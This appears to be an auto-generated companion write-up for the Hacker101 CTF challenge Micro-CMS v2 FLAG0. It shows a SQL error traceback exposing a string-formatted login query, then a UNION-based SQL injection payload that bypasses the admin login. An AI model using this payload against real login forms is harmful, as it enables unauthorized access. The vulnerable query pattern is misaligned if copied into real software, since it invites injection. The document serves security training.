# Micro-CMS v2 - FLAG0

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5C13CB042A1D0ED2`
> Repository: testert1ng/hacker101-ctf
> Original path: micro-cms_v2/flag0/README.md
> Source: https://github.com/testert1ng/hacker101-ctf/blob/dabdea75ac6d72ae5796e5809f4a9330ff9ec301/micro-cms_v2/flag0/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `scripting`
**Platform:** Hacker 101 CTF
**Difficulty:** 

## Description

Try create a new page. Redirect to log in page. Try with weak password. Not working.

## Concept

Try create a new page. Redirect to log in page. Try with weak password. Not working.

## Objective

Reproduce the documented solution for Micro-CMS v2 - FLAG0 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 0x02 Try Add '
- 0x03 Bypass Login
- 0x03 Bypass Login (command 2)

## Tools

file

## Phases

### analysis: 0x02 Try Add '

Get SQL error page

Documented artifact:
Traceback (most recent call last):
  File "./main.py", line 145, in do_login
    if cur.execute('SELECT password FROM admins WHERE username=\'%s\'' % request.form['username'].replace('%', '%%')) == 0:
  File "/usr/local/lib/python2.7/site-packages/MySQLdb/cursors.py", line 255, in execute
    self.errorhandler(self, exc, value)
  File "/usr/local/lib/python2.7/site-packages/MySQLdb/connections.py", line 50, in defaulterrorhandler
    raise errorvalue
ProgrammingError: (1064, "You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near ''' at line 1")

### exploitation: 0x03 Bypass Login

USERNAME = and PASSWORD = 123

Documented artifact:
' UNION SELECT '123' AS password#

### exploitation: 0x03 Bypass Login (command 2)

USERNAME = and PASSWORD = 123

Documented artifact:
SELECT password FROM admins WHERE username='admin' UNION SELECT '123' AS password#

## Source

- Repository: `testert1ng/hacker101-ctf`
- Path: `micro-cms_v2/flag0/README.md`
- Commit: `dabdea75ac6d72ae5796e5809f4a9330ff9ec301`
- URL: https://github.com/testert1ng/hacker101-ctf/blob/dabdea75ac6d72ae5796e5809f4a9330ff9ec301/micro-cms_v2/flag0/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
